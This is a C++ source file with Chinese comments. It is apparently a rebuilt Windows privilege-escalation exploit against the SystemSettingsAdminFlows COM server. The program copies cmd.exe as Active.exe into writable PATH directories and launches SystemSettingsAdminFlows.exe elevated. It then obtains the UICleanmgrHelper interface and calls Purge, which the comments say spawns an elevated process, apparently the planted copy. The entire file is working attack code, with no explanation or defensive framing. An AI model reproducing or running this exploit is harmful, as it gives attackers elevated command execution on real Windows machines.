#include <Windows.h>
#include <iostream>
#include <tlhelp32.h>
#include <shellapi.h>
// IID_IUnknown
const IID IID_IUnknown_ = { 0x00000000, 0x0000, 0x0000, {0xC0, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x46} };
// 对应 exp 中 rclsid: A7246883-0625-4321-94D2-A9B121E7E63A (SystemSettingsAdminFlows.exe)
const CLSID CLSID_SystemSettingsAdminFlows = {
    0xA7246883, 0x0625, 0x4321, {0x94, 0xD2, 0xA9, 0xB1, 0x21, 0xE7, 0xE6, 0x3A}
};
// IID_UICleanmgrAdminHelper: {568B3205-1D4C-4C0D-8CEA-9A360F67F107}
const IID IID_UICleanmgrAdminHelper = {
    0x568b3205, 0x1d4c, 0x4c0d, {0x8c, 0xea, 0x9a, 0x36, 0x0f, 0x67, 0xf1, 0x07}
};
// 接口定义
struct UICleanmgrHelper : public IUnknown {
    virtual HRESULT STDMETHODCALLTYPE Initialize(const wchar_t* pVolumePath) = 0;
    virtual HRESULT STDMETHODCALLTYPE GetCount(unsigned long long* pCount) = 0;
    virtual HRESULT STDMETHODCALLTYPE GetGUID(unsigned long long index, void** ppStr) = 0;
    virtual HRESULT STDMETHODCALLTYPE GetDisplayName(unsigned long long index, void** ppStr) = 0;
    virtual HRESULT STDMETHODCALLTYPE GetPluginSubKeyName(unsigned long long index, void** ppStr) = 0;
    virtual HRESULT STDMETHODCALLTYPE GetDescription(unsigned long long index, void** ppStr) = 0;
    virtual HRESULT STDMETHODCALLTYPE GetAutorun(unsigned long long index, int* pOut) = 0;
    virtual HRESULT STDMETHODCALLTYPE Scan(unsigned long long index, unsigned long long* pOut) = 0;
    virtual HRESULT STDMETHODCALLTYPE Purge(unsigned long long index, unsigned long long flags) = 0;
};
struct UICleanmgrAdminHelper : public IUnknown {
    virtual HRESULT STDMETHODCALLTYPE CreateCleanmgrHelper(UICleanmgrHelper** ppHelper) = 0;
};

static int GetSystemSettingsAdminFlowsPID()
{
    HANDLE hSnapshot;
    DWORD targetPID = 0;
    PROCESSENTRY32W pe;
    // 1. 创建系统所有进程的快照 (TH32CS_SNAPPROCESS = 2)
    hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);

    // 如果快照创建失败，返回 0
    if (hSnapshot == INVALID_HANDLE_VALUE)
    {
        return targetPID;
    }
    // 2. 初始化 PROCESSENTRY32W 结构体
    ZeroMemory(&pe, sizeof(PROCESSENTRY32W));
    pe.dwSize = sizeof(PROCESSENTRY32W);
    // 3. 获取第一个进程信息
    if (Process32FirstW(hSnapshot, &pe))
    {
        // 4. 遍历所有进程
        do
        {
            // 若进程名匹配 "SystemSettingsAdminFlows.exe" 则跳出循环
            if (_wcsicmp(pe.szExeFile, L"SystemSettingsAdminFlows.exe") == 0)
            {
                targetPID = pe.th32ProcessID;
				printf("[+] Found SystemSettingsAdminFlows.exe with PID: %lu\n", targetPID);
                break;
            }
        } while (Process32NextW(hSnapshot, &pe)); // 获取下一个进程
    }
    // 5. 关闭句柄
    CloseHandle(hSnapshot);

    // 6. 返回找到的进程 PID (如果没找到则为初始值 0)
    return targetPID;
}

static int CopyCmdToPathAsActiveExe()
{
    char ExistingFileName[MAX_PATH];
    char NewFileName[MAX_PATH];
    char* context = NULL;
    char* token;
    // 1. 获取 PATH 环境变量
	char* Buffer = (char*)malloc(0x1000);
    if (GetEnvironmentVariableA("PATH", Buffer, 0x1000) == 0)
    {
        free(Buffer);
        return 0;
    }
    // 2. 获取系统的 System32 目录 (如 C:\Windows\System32)
    GetSystemDirectoryA(ExistingFileName, MAX_PATH);
    // 3. 拼接 "\\cmd.exe" -> C:\Windows\System32\cmd.exe
    // 原程序使用 sub_1400080F0，实际就是 strcat_s
    strcat_s(ExistingFileName, MAX_PATH, "\\cmd.exe");
    // 4. 使用分号 ";" 对 PATH 环境变量进行分割
    // 原程序使用 sub_140004C50，实际就是 strtok_s
    token = strtok_s(Buffer, ";", &context);
    if (token == NULL)
    {
    FailLabel:
        printf("[-] All PATH dirs failed\n");
        return 0;
    }
    // 5. 遍历 PATH 中的每一个目录
    while (1)
    {
        // 拼接目标路径：<PATH_DIR>\Active.exe
        sprintf_s(NewFileName, MAX_PATH, "%s\\Active.exe", token);
        // 尝试复制 cmd.exe 到这个新的路径
        if (CopyFileA(ExistingFileName, NewFileName, FALSE))
        {
            // 复制成功，跳出循环
            break;
        }
        // 复制失败（比如没权限），尝试下一个 PATH 目录
        token = strtok_s(NULL, ";", &context);
        if (token == NULL)
        {
            goto FailLabel;
        }
    }
    printf("[+] Copied to: %s\n", NewFileName);
    return 1;
}


int main() {
    CopyCmdToPathAsActiveExe();
	int pid = GetSystemSettingsAdminFlowsPID();
    if (pid == 0) {
        // 1. 触发 UAC 提权并启动外置 COM 服务器
        std::cout << "[*] Launching SystemSettingsAdminFlows.exe elevated..." << std::endl;
        SHELLEXECUTEINFOW pExecInfo = { sizeof(SHELLEXECUTEINFOW) };
        pExecInfo.lpVerb = L"runas";
        pExecInfo.lpFile = L"C:\\Windows\\System32\\SystemSettingsAdminFlows.exe";
        pExecInfo.lpParameters = L"CleanmgrAdminHelper";
        pExecInfo.fMask = SEE_MASK_NOCLOSEPROCESS; // 为了能拿到句柄等待
        pExecInfo.nShow = SW_HIDE;
        if (!ShellExecuteExW(&pExecInfo)) {
            std::cout << "[-] ShellExecuteEx failed: " << GetLastError() << std::endl;
            return -1;
        }
        // 等待服务注册完毕
        std::cout << "[*] Waiting for server to initialize..." << std::endl;
        WaitForInputIdle(pExecInfo.hProcess, 30000);
        Sleep(2000); // 额外缓冲时间
        CloseHandle(pExecInfo.hProcess);
    }
    CoInitializeEx(NULL, COINIT_MULTITHREADED);
    // 2. 通过 CLSCTX_LOCAL_SERVER 获取 IUnknown 代理
    std::cout << "[*] CoCreateInstance(CLSCTX_LOCAL_SERVER)..." << std::endl;
    IUnknown* pUnk = nullptr;
    HRESULT hr = CoCreateInstance(CLSID_SystemSettingsAdminFlows, NULL, CLSCTX_LOCAL_SERVER, IID_IUnknown_,
        (void**)&pUnk);

    if (FAILED(hr) || !pUnk) {
        std::cout << "[-] CoCreateInstance failed: " << std::hex << hr << std::endl;
        CoUninitialize();
        return -1;
    }
    // 3. QI 获取 UICleanmgrAdminHelper
    UICleanmgrAdminHelper* pAdminHelper = nullptr;
    hr = pUnk->QueryInterface(IID_UICleanmgrAdminHelper, (void**)&pAdminHelper);
    pUnk->Release();
    if (SUCCEEDED(hr) && pAdminHelper) {
        UICleanmgrHelper* pHelper = nullptr;

        // 4. 获取执行 Purge(CreateProcess) 的真实接口
        hr = pAdminHelper->CreateCleanmgrHelper(&pHelper);
        if (SUCCEEDED(hr) && pHelper) {
            std::cout << "[+] Successfully obtained UICleanmgrHelper (Elevated)." << std::endl;

            // 5. 初始化必须传递合法的系统盘符
            hr = pHelper->Initialize(L"C:");
            std::cout << "[+] Initialize returned: " << std::hex << hr << std::endl;

            if (SUCCEEDED(hr)) {
                unsigned long long count = 0;
                pHelper->GetCount(&count);
                std::cout << "[+] Plugin count = " << std::dec << count << std::endl;

                if (count > 0) {
                    std::cout << "[*] Executing Purge (CreateProcessW elevated)..." << std::endl;
                    hr = pHelper->Purge(0, 0);
                    std::cout << "[+] Purge returned: " << std::hex << hr << std::endl;
                }
            }
            pHelper->Release();
        }
        else {
            std::cout << "[-] CreateCleanmgrHelper failed: " << std::hex << hr << std::endl;
        }
        pAdminHelper->Release();
    }
    else {
        std::cout << "[-] QueryInterface failed: " << std::hex << hr << std::endl;
    }
    CoUninitialize();
    return 0;
}
